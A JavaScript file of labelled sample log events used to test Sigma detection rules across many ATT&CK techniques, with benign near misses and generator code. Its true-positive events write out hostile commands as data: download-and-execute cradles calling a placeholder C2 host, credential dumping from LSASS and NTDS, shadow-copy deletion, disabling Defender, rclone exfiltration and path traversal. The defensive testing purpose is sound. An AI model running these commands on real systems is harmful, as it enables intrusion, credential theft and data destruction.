/* ============ Sample events for every packaged detection ============
   tp = events the rule should fire on; nm = a benign "near miss" that looks similar but should stay quiet.
   burst (correlation rules only): copies of tp generated inside the rule's timespan, cycling the listed values.
   Placeholders: {H} host prefix, {D} domain, {U} user, {C2} C2 domain, {IP} external IP, {EXT} ransom extension,
   {HEX32} a fresh 32-char hex label, {N} the copy number. All names and addresses are reserved/documentation values.
   tools/test/sigma_events.py executes every Sigma rule against these events: tp must match, nm must not.
   Rules in VAR (08b_variants.js) also get variant events (wk_expect: variant), built from tp[0], after the near misses. */
const EV_ENV={
  "windows/process_creation":{EventID:1,Channel:"Microsoft-Windows-Sysmon/Operational"},
  "windows/file_event":{EventID:11,Channel:"Microsoft-Windows-Sysmon/Operational"},
  "windows/registry_set":{EventID:13,Channel:"Microsoft-Windows-Sysmon/Operational",EventType:"SetValue"},
  "windows/create_remote_thread":{EventID:8,Channel:"Microsoft-Windows-Sysmon/Operational"},
  "windows/process_access":{EventID:10,Channel:"Microsoft-Windows-Sysmon/Operational"},
  "windows/driver_load":{EventID:6,Channel:"Microsoft-Windows-Sysmon/Operational"},
  "windows/image_load":{EventID:7,Channel:"Microsoft-Windows-Sysmon/Operational"},
  "windows/ps_script":{EventID:4104,Channel:"Microsoft-Windows-PowerShell/Operational"},
  "windows/security":{Channel:"Security"},
  "windows/system":{Channel:"System"},
  "azure/auditlogs":{Category:"AuditLogs"},
  "azure/signinlogs":{Category:"SignInLogs",AppDisplayName:"Office 365 Exchange Online"},
  "m365/exchange":{Workload:"Exchange",RecordType:"ExchangeAdmin"},
  "aws/cloudtrail":{awsRegion:"us-east-1",eventType:"AwsApiCall"},
  "esxi/vobd":{},"esxi/shell":{},"linux/process_creation":{},
  "proxy":{},"firewall":{},"dns":{},"webserver":{}
};
const EVT={
 "T1566.001":{tp:[{Image:"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",TargetFilename:"C:\\Users\\{U}\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Q3K1\\Q3_Budget_Review.iso"}],
  nm:[{Image:"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",TargetFilename:"C:\\Users\\{U}\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Q3K1\\Q3_Budget_Review.pdf"}]},
 "T1204.002":{tp:[{ParentImage:"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",Image:"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",CommandLine:"powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"}],
  nm:[{ParentImage:"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",Image:"C:\\Windows\\splwow64.exe",CommandLine:"C:\\Windows\\splwow64.exe 12288"}]},
 "T1059.001":{tp:[{ScriptBlockText:"$w=New-Object Net.WebClient;IEX ($w.DownloadString('https://{C2}/s.ps1'))"}],
  nm:[{ScriptBlockText:"Get-ChildItem -Path C:\\Logs -Filter *.log | Where-Object LastWriteTime -lt (Get-Date).AddDays(-30) | Remove-Item"}]},
 "T1053.005":{tp:[{EventID:4698,SubjectUserName:"{U}",TaskName:"\\OneDriveStandaloneUpdate",TaskContent:"<Exec><Command>C:\\ProgramData\\Update\\OneDriveUpdate.exe</Command></Exec>"}],
  nm:[{EventID:4698,SubjectUserName:"SYSTEM",TaskName:"\\GoogleUpdateTaskMachineUA",TaskContent:"<Exec><Command>C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe</Command><Arguments>/ua /installsource scheduler</Arguments></Exec>"}]},
 "T1547.001":{tp:[{Image:"C:\\Users\\Public\\Libraries\\sync.exe",TargetObject:"HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync",Details:"C:\\Users\\Public\\Libraries\\sync.exe"}],
  nm:[{Image:"C:\\Program Files\\WindowsApps\\MSTeams\\ms-teams.exe",TargetObject:"HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\ms-teams",Details:"C:\\Program Files\\WindowsApps\\MSTeams\\ms-teams.exe --autostart"}]},
 "T1055":{tp:[{SourceImage:"C:\\Users\\Public\\Libraries\\sync.exe",TargetImage:"C:\\Windows\\explorer.exe",StartFunction:"LoadLibraryW"}],
  nm:[{SourceImage:"C:\\Program Files\\NVDA\\nvda.exe",TargetImage:"C:\\Windows\\explorer.exe",StartFunction:"LoadLibraryW"}]},
 "T1003.001":{tp:[{SourceImage:"C:\\Users\\{U}\\AppData\\Local\\Temp\\pd64.exe",TargetImage:"C:\\Windows\\system32\\lsass.exe",GrantedAccess:"0x1fffff"}],
  nm:[{SourceImage:"C:\\Users\\{U}\\AppData\\Local\\Temp\\perfhelper.exe",TargetImage:"C:\\Windows\\system32\\lsass.exe",GrantedAccess:"0x1000"},
      {SourceImage:"C:\\Windows\\System32\\svchost.exe",TargetImage:"C:\\Windows\\system32\\lsass.exe",GrantedAccess:"0x1410"}]},
 "T1003.003":{tp:[{Image:"C:\\Windows\\System32\\ntdsutil.exe",CommandLine:"ntdsutil.exe \"ac i ntds\" \"ifm\" \"create full C:\\ProgramData\\ifm\" q q"}],
  nm:[{Image:"C:\\Windows\\System32\\vssadmin.exe",CommandLine:"vssadmin.exe list shadows"}]},
 "T1558.003":{tp:[{EventID:4769,TargetUserName:"{U}@{D}",ServiceName:"svc_sql",TicketEncryptionType:"0x17",IpAddress:"::ffff:10.20.4.31",Status:"0x0"}],
  burst:{ServiceName:["svc_sql","svc_backup","svc_web","svc_sharepoint","svc_reporting","svc_crm","svc_ftp","svc_monitor","svc_print","svc_batch","svc_etl","svc_scan"]},
  nm:[{EventID:4769,TargetUserName:"{U}@{D}",ServiceName:"svc_sql",TicketEncryptionType:"0x12",IpAddress:"::ffff:10.20.4.31",Status:"0x0"}]},
 "T1021.001":{tp:[{EventID:4624,LogonType:10,TargetUserName:"{U}",WorkstationName:"{H}-WKS-07",IpAddress:"10.20.6.41"}],
  nm:[{EventID:4624,LogonType:10,TargetUserName:"adm_{U}",WorkstationName:"PAW-ADM-02",IpAddress:"10.20.1.12"}]},
 "T1021.002":{tp:[{EventID:5145,SubjectUserName:"{U}",ShareName:"\\\\*\\ADMIN$",RelativeTargetName:"Temp\\svcupd.exe",IpAddress:"10.20.6.41"}],
  nm:[{EventID:5145,SubjectUserName:"{U}",ShareName:"\\\\*\\SYSVOL",RelativeTargetName:"{D}\\scripts\\logon.bat",IpAddress:"10.20.6.41"}]},
 "T1550.002":{tp:[{EventID:4624,LogonType:9,LogonProcessName:"seclogo",AuthenticationPackageName:"Negotiate",TargetUserName:"{U}"}],
  nm:[{EventID:4624,LogonType:3,LogonProcessName:"NtLmSsp",AuthenticationPackageName:"NTLM",TargetUserName:"{U}"}]},
 "T1047":{tp:[{ParentImage:"C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",Image:"C:\\Windows\\System32\\cmd.exe",CommandLine:"cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__1702551 2>&1"}],
  nm:[{ParentImage:"C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",Image:"C:\\Windows\\System32\\msiexec.exe",CommandLine:"msiexec.exe /i C:\\Windows\\Temp\\agent.msi /qn"}]},
 "T1021.006":{tp:[{ParentImage:"C:\\Windows\\System32\\wsmprovhost.exe",Image:"C:\\Windows\\System32\\certutil.exe",CommandLine:"certutil.exe -decode C:\\ProgramData\\a.b64 C:\\ProgramData\\a.exe"}],
  nm:[{ParentImage:"C:\\Windows\\System32\\wsmprovhost.exe",Image:"C:\\Windows\\System32\\gpupdate.exe",CommandLine:"gpupdate.exe /target:computer"}]},
 "T1543.003":{tp:[{EventID:7045,Provider_Name:"Service Control Manager",ServiceName:"RTCore64",ImagePath:"C:\\Users\\Public\\RTCore64.sys",ServiceType:"kernel mode driver",StartType:"demand start"}],
  nm:[{EventID:7045,Provider_Name:"Service Control Manager",ServiceName:"nvlddmkm",ImagePath:"\\SystemRoot\\System32\\drivers\\nvlddmkm.sys",ServiceType:"kernel mode driver",StartType:"demand start"}]},
 "T1068":{tp:[{ImageLoaded:"C:\\ProgramData\\Drv\\RTCore64.sys",Signed:"true",Signature:"Micro-Star Int'l Co. Ltd."}],
  nm:[{ImageLoaded:"C:\\Windows\\System32\\drivers\\iaStorVD.sys",Signed:"true",Signature:"Intel Corporation"}]},
 "T1685":{tp:[{Image:"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",CommandLine:"powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true"}],
  nm:[{Image:"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",CommandLine:"powershell.exe Get-MpPreference | Select-Object DisableRealtimeMonitoring"}]},
 "T1685.005":{tp:[{EventID:1102,SubjectUserName:"{U}"}],
  nm:[{EventID:4719,SubjectUserName:"{U}",CategoryId:"%%8274"}]},
 "T1490":{tp:[{Image:"C:\\Windows\\System32\\vssadmin.exe",CommandLine:"vssadmin.exe delete shadows /all /quiet"}],
  nm:[{Image:"C:\\Windows\\System32\\vssadmin.exe",CommandLine:"vssadmin.exe list shadows"}]},
 "T1489":{tp:[{Image:"C:\\Windows\\System32\\net.exe",CommandLine:"net.exe stop MSSQLSERVER /y"}],
  nm:[{Image:"C:\\Windows\\System32\\net.exe",CommandLine:"net.exe start MSSQLSERVER"}]},
 "T1486":{tp:[{Image:"C:\\ProgramData\\svc\\lock.exe",TargetFilename:"\\\\{H}-FS-01\\Finance\\Q{N}\\ledger_{N}.xlsx.{EXT}"}],burst:{},
  nm:[{Image:"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",TargetFilename:"\\\\{H}-FS-01\\Finance\\Q3\\ledger.xlsx"}]},
 "T1560.001":{tp:[{Image:"C:\\Program Files\\7-Zip\\7z.exe",CommandLine:"7z.exe a -tzip -pTr41ning -mhe=on C:\\ProgramData\\out\\src.zip \\\\{H}-FS-01\\Engineering"}],
  nm:[{Image:"C:\\Program Files\\7-Zip\\7z.exe",CommandLine:"7z.exe x C:\\Users\\{U}\\Downloads\\drivers.zip -oC:\\Temp\\drivers"}]},
 "T1567.002":{tp:[{"c-useragent":"rclone/v1.68.2","cs-method":"PUT","cs-bytes":52428800,"cs-host":"storage.{C2}",src_ip:"10.20.4.15"}],
  nm:[{"c-useragent":"Microsoft SkyDriveSync 24.201.1006.0005","cs-method":"PUT","cs-bytes":2048000,"cs-host":"files.example.com",src_ip:"10.20.6.41"}]},
 "T1041":{tp:[{action:"allow",src_ip:"10.20.4.15",dst_ip:"{IP}",dst_port:443,bytes_out:734003200}],
  nm:[{action:"allow",src_ip:"10.20.4.15",dst_ip:"203.0.113.80",dst_port:443,bytes_out:18200000}]},
 "T1071.004":{tp:[{src_ip:"10.20.6.41",query:"{HEX32}.{C2}",query_type:"TXT"}],burst:{},
  nm:[{src_ip:"10.20.6.41",query:"login.microsoftonline.com",query_type:"A"}]},
 "T1105":{tp:[{Image:"C:\\Windows\\System32\\certutil.exe",CommandLine:"certutil.exe -urlcache -split -f http://{C2}/a.bin C:\\ProgramData\\a.bin"}],
  nm:[{Image:"C:\\Windows\\System32\\certutil.exe",CommandLine:"certutil.exe -verify C:\\Certs\\root.cer"}]},
 "T1219":{tp:[{Image:"C:\\Users\\{U}\\Downloads\\AnyDesk.exe",CommandLine:"\"C:\\Users\\{U}\\Downloads\\AnyDesk.exe\" --start-with-win --silent"}],
  nm:[{Image:"C:\\Program Files\\Sanctioned\\AnyDesk\\AnyDesk.exe",CommandLine:"\"C:\\Program Files\\Sanctioned\\AnyDesk\\AnyDesk.exe\" --service"},
      {Image:"C:\\Program Files\\Sanctioned\\NetSupport\\client32.exe",OriginalFileName:"client32.exe",CommandLine:"\"C:\\Program Files\\Sanctioned\\NetSupport\\client32.exe\""}]},
 "T1572":{tp:[{Image:"C:\\ProgramData\\cf\\cloudflared.exe",CommandLine:"cloudflared.exe tunnel --url rdp://localhost:3389"}],
  nm:[{Image:"C:\\Windows\\System32\\OpenSSH\\ssh.exe",CommandLine:"ssh.exe {U}@bastion.{D}"}]},
 "T1090.001":{tp:[{Image:"C:\\Windows\\System32\\netsh.exe",CommandLine:"netsh interface portproxy add v4tov4 listenport=8443 connectaddress=10.20.4.15 connectport=3389"}],
  nm:[{Image:"C:\\Windows\\System32\\netsh.exe",CommandLine:"netsh interface portproxy show all"}]},
 "T1505.003":{tp:[{ParentImage:"C:\\Windows\\System32\\inetsrv\\w3wp.exe",Image:"C:\\Windows\\System32\\whoami.exe",CommandLine:"whoami.exe /all"}],
  nm:[{ParentImage:"C:\\Windows\\System32\\inetsrv\\w3wp.exe",Image:"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe",CommandLine:"csc.exe /noconfig @C:\\Windows\\Temp\\x1y2.cmdline"}]},
 "T1190":{tp:[{"c-ip":"{IP}","cs-method":"GET","cs-uri-stem":"/download","cs-uri-query":"file=../../../../etc/passwd","sc-status":200}],
  nm:[{"c-ip":"198.51.100.23","cs-method":"GET","cs-uri-stem":"/reports","cs-uri-query":"page=2&sort=asc","sc-status":200}]},
 "T1087.002":{tp:[{Image:"C:\\ProgramData\\AdFind.exe",CommandLine:"AdFind.exe -f \"objectcategory=computer\" -csv name operatingSystem"}],
  nm:[{Image:"C:\\Windows\\System32\\net.exe",CommandLine:"net.exe group \"Domain Admins\""}]},
 "T1482":{tp:[{Image:"C:\\Windows\\System32\\nltest.exe",CommandLine:"nltest.exe /domain_trusts /all_trusts"}],
  nm:[{Image:"C:\\Windows\\System32\\nltest.exe",CommandLine:"nltest.exe /sc_query:{D}"}]},
 "T1574.001":{tp:[{Image:"C:\\ProgramData\\Update\\vlc.exe",ImageLoaded:"C:\\ProgramData\\Update\\libvlc.dll",Signed:"false"}],
  nm:[{Image:"C:\\ProgramData\\Update\\vlc.exe",ImageLoaded:"C:\\ProgramData\\Update\\libvlc.dll",Signed:"true"}]},
 "T1136.001":{tp:[{EventID:4720,SubjectUserName:"{U}",TargetUserName:"svc_backup2"}],
  nm:[{EventID:4722,SubjectUserName:"{U}",TargetUserName:"svc_backup2"}]},
 "T1136.002":{tp:[{EventID:4728,SubjectUserName:"{U}",TargetUserName:"Domain Admins",MemberName:"CN=svc_backup2,OU=Service,DC=corp"}],
  nm:[{EventID:4728,SubjectUserName:"{U}",TargetUserName:"Marketing Staff",MemberName:"CN=new.hire,OU=Users,DC=corp"}]},
 "T1484.001":{tp:[{EventID:5136,SubjectUserName:"{U}",ObjectClass:"groupPolicyContainer",AttributeLDAPDisplayName:"gPCMachineExtensionNames"}],
  nm:[{EventID:5136,SubjectUserName:"{U}",ObjectClass:"groupPolicyContainer",AttributeLDAPDisplayName:"description"}]},
 "T1556.006":{tp:[{"properties.message":"User registered security info",InitiatedBy:"{U}@{D}"}],nm:[{"properties.message":"User started security info registration",InitiatedBy:"{U}@{D}"}]},
 "T1098.003":{tp:[{"properties.message":"Add member to role",InitiatedBy:"{U}@{D}",TargetRole:"Global Administrator"}],nm:[{"properties.message":"Remove member from role",InitiatedBy:"{U}@{D}",TargetRole:"Global Administrator"}]},
 "T1098.005":{tp:[{"properties.message":"Register device",InitiatedBy:"{U}@{D}"}],nm:[{"properties.message":"Update device",InitiatedBy:"{U}@{D}"}]},
 "T1556.009":{tp:[{"properties.message":"Update conditional access policy",InitiatedBy:"{U}@{D}"}],nm:[{"properties.message":"Add conditional access policy",InitiatedBy:"{U}@{D}"}]},
 "T1484.002":{tp:[{"properties.message":"Set domain authentication",InitiatedBy:"{U}@{D}"}],nm:[{"properties.message":"Verify domain",InitiatedBy:"{U}@{D}"}]},
 "T1528":{tp:[{"properties.message":"Consent to application",InitiatedBy:"{U}@{D}",TargetApp:"Mail Archiver Pro"}],nm:[{"properties.message":"Add application",InitiatedBy:"{U}@{D}",TargetApp:"Mail Archiver Pro"}]},
 "T1098.001":{tp:[{"properties.message":"Add service principal credentials",InitiatedBy:"{U}@{D}"}],nm:[{"properties.message":"Remove service principal credentials",InitiatedBy:"{U}@{D}"}]},
 "T1621":{tp:[{ResultType:500121,UserPrincipalName:"{U}@{D}",IPAddress:"{IP}"}],burst:{},
  nm:[{ResultType:0,UserPrincipalName:"{U}@{D}",IPAddress:"10.20.6.41"}]},
 "T1110.003":{tp:[{ResultType:50126,UserPrincipalName:"user{N}@{D}",IPAddress:"{IP}"}],burst:{},
  nm:[{ResultType:0,UserPrincipalName:"{U}@{D}",IPAddress:"10.20.6.41"}]},
 "T1564.008":{tp:[{Operation:"New-InboxRule",UserId:"{U}@{D}",Parameters:"-Name . -SubjectContainsWords invoice,payment -MoveToFolder RSS Feeds -MarkAsRead True"}],
  nm:[{Operation:"New-InboxRule",UserId:"{U}@{D}",Parameters:"-Name Newsletters -From news@vendor.example -MoveToFolder Newsletters"}]},
 "T1114.003":{tp:[{Operation:"Set-Mailbox",UserId:"{U}@{D}",Parameters:"-Identity {U} -ForwardingSmtpAddress smtp:archive@mail-relay.example -DeliverToMailboxAndForward True"}],
  nm:[{Operation:"Set-Mailbox",UserId:"{U}@{D}",Parameters:"-Identity {U} -ProhibitSendQuota 49GB"}]},
 "T1098.002":{tp:[{Operation:"Add-MailboxPermission",UserId:"{U}@{D}",Parameters:"-Identity cfo -User {U} -AccessRights FullAccess -InheritanceType All"}],
  nm:[{Operation:"Add-MailboxPermission",UserId:"{U}@{D}",Parameters:"-Identity cfo -User {U} -AccessRights ReadPermission"}]},
 "T1685.002":{tp:[{eventSource:"cloudtrail.amazonaws.com",eventName:"StopLogging",sourceIPAddress:"{IP}",userIdentity_arn:"arn:aws:iam::111122223333:user/ci-deploy"}],
  nm:[{eventSource:"cloudtrail.amazonaws.com",eventName:"DescribeTrails",sourceIPAddress:"{IP}",userIdentity_arn:"arn:aws:iam::111122223333:user/ci-deploy"}]},
 "T1136.003":{tp:[{eventSource:"iam.amazonaws.com",eventName:"CreateUser",sourceIPAddress:"{IP}",userIdentity_arn:"arn:aws:iam::111122223333:user/ci-deploy"}],
  nm:[{eventSource:"iam.amazonaws.com",eventName:"GetUser",sourceIPAddress:"{IP}",userIdentity_arn:"arn:aws:iam::111122223333:user/ci-deploy"}]},
 "T1537":{tp:[{eventSource:"ec2.amazonaws.com",eventName:"ModifySnapshotAttribute",sourceIPAddress:"{IP}",requestParameters:"createVolumePermission add userId=444455556666"}],
  nm:[{eventSource:"ec2.amazonaws.com",eventName:"DescribeSnapshots",sourceIPAddress:"{IP}",requestParameters:"ownersSet self"}]},
 "T1485.001":{tp:[{eventSource:"s3.amazonaws.com",eventName:"PutBucketLifecycle",sourceIPAddress:"{IP}",requestParameters:"bucketName=prod-backups Expiration Days=1"}],
  nm:[{eventSource:"s3.amazonaws.com",eventName:"GetBucketLifecycle",sourceIPAddress:"{IP}",requestParameters:"bucketName=prod-backups"}]},
 "T1021.004":{tp:[{hostname:"esx01.{D}",Message:"SSH access has been enabled."}],nm:[{hostname:"esx01.{D}",Message:"SSH access has been disabled."}]},
 "T1529":{tp:[{hostname:"esx01.{D}",user:"root",CommandLine:"vim-cmd vmsvc/power.off 12"}],nm:[{hostname:"esx01.{D}",user:"root",CommandLine:"vim-cmd vmsvc/getallvms"}]},
 "T1059.007":{tp:[{ParentImage:"/usr/bin/node",Image:"/usr/bin/curl",CommandLine:"curl -sL https://{C2}/p.sh -o /tmp/p.sh",User:"builder"}],
  nm:[{ParentImage:"/usr/bin/node",Image:"/usr/bin/git",CommandLine:"git rev-parse HEAD",User:"builder"}]},
 "T1218.011":{tp:[{Image:"C:\\Windows\\System32\\rundll32.exe",CommandLine:"rundll32.exe C:\\ProgramData\\Update\\x64.dll,Start"}],
  nm:[{Image:"C:\\Windows\\System32\\rundll32.exe",CommandLine:"rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL desk.cpl"}]}
};
function evLsKey(ls){return (ls.product?ls.product+"/":"")+(ls.category||ls.service||"");}
function evFill(v,ctx,n,rnd){
  if(typeof v!=="string")return v;
  return v.replace(/\{HEX32\}/g,()=>{let s="";for(let i=0;i<32;i++)s+="0123456789abcdef"[Math.floor(rnd()*16)];return s;})
          .replace(/\{N\}/g,String(n)).replace(/\{(\w+)\}/g,(m,k)=>ctx[k]!==undefined?String(ctx[k]).replace(/\[\.\]/g,"."):m);
}
/* Build the labelled sample events for one rule in a scenario. t0 = epoch ms for the first event.
   Variants follow the near misses, only those this scenario's actor would use; opt.soph overrides the tier (5 = all). */
function ruleEvents(id,d,t0,opt){
  const e=EVT[id],R0=DET[id];if(!e||!R0)return [];
  const rnd=mulberry32(xmur3(d.seedStr+"|ev|"+id)());
  const host=(R0.ls.product==="windows")?d.ctx.H+"-SRV-03."+d.ctx.D:undefined;
  const base=Object.assign({},EV_ENV[evLsKey(R0.ls)]||{});
  const out=[];let t=t0;
  const mk=(src,expect,n,extra)=>{const o={"@timestamp":new Date(t).toISOString()};
    if(host&&!("Computer" in src))o.Computer=host;
    Object.assign(o,base);Object.keys(src).forEach(k=>o[k]=evFill(src[k],d.ctx,n,rnd));Object.assign(o,extra||{});
    o.wk_rule=id;o.wk_expect=expect;o.wk_logsource=evLsKey(R0.ls);return o;};
  if(e.burst&&R0.corr){
    const need=R0.corr.gte+Math.max(2,Math.round(R0.corr.gte*.2));const span=parseInt(R0.corr.timespan,10)*(/m$/.test(R0.corr.timespan)?60000:1000);
    const step=Math.max(500,Math.floor(span*.8/need));const keys=Object.keys(e.burst);
    for(let i=0;i<need;i++){const ex={};keys.forEach(k=>{const vs=e.burst[k];ex[k]=vs[i%vs.length];});
      out.push(mk(e.tp[0],"fire",i+1,ex));t+=step;}
  } else e.tp.forEach((ev,i)=>{out.push(mk(ev,"fire",i+1));t+=ri2(rnd,20,90)*1000;});
  t+=ri2(rnd,60,300)*1000;
  e.nm.forEach((ev,i)=>{out.push(mk(ev,"quiet",i+1));t+=ri2(rnd,20,90)*1000;});
  varFor(id,(opt&&opt.soph)||d.soph).forEach((v,i)=>{
    const ex={wk_variant:v.c,wk_variant_why:v.why,wk_ms:v.ms,wk_packaged_catches:v.caught};if(HARD[id])ex.wk_hardened_catches=v.hard;
    out.push(mk(Object.assign({},e.tp[0],v.ev),"variant",i+1,ex));t+=ri2(rnd,20,90)*1000;});
  return out;
}
function ri2(rnd,a,b){return a+Math.floor(rnd()*(b-a+1));}
/* NDJSON download: one event per line. */
function sampleLogs(d){const ev=scenarioEvents(d);return ev.length?ev.map(e=>JSON.stringify(e)).join('\n')+'\n':'';}
/* All sample events for a scenario, in plan order, about 12 minutes apart. */
function scenarioEvents(d){
  const day=xmur3(d.seedStr+"|day")()%300;const t0=Date.UTC(2026,0,5,14,0,0)+day*86400000;
  const seen=new Set();let t=t0;const out=[];
  d.flat.forEach(s=>{if(!DET[s.id]||!EVT[s.id]||seen.has(s.id))return;seen.add(s.id);
    const ev=ruleEvents(s.id,d,t);out.push(...ev);t=Date.parse(ev[ev.length-1]["@timestamp"])+12*60000;});
  return out;
}
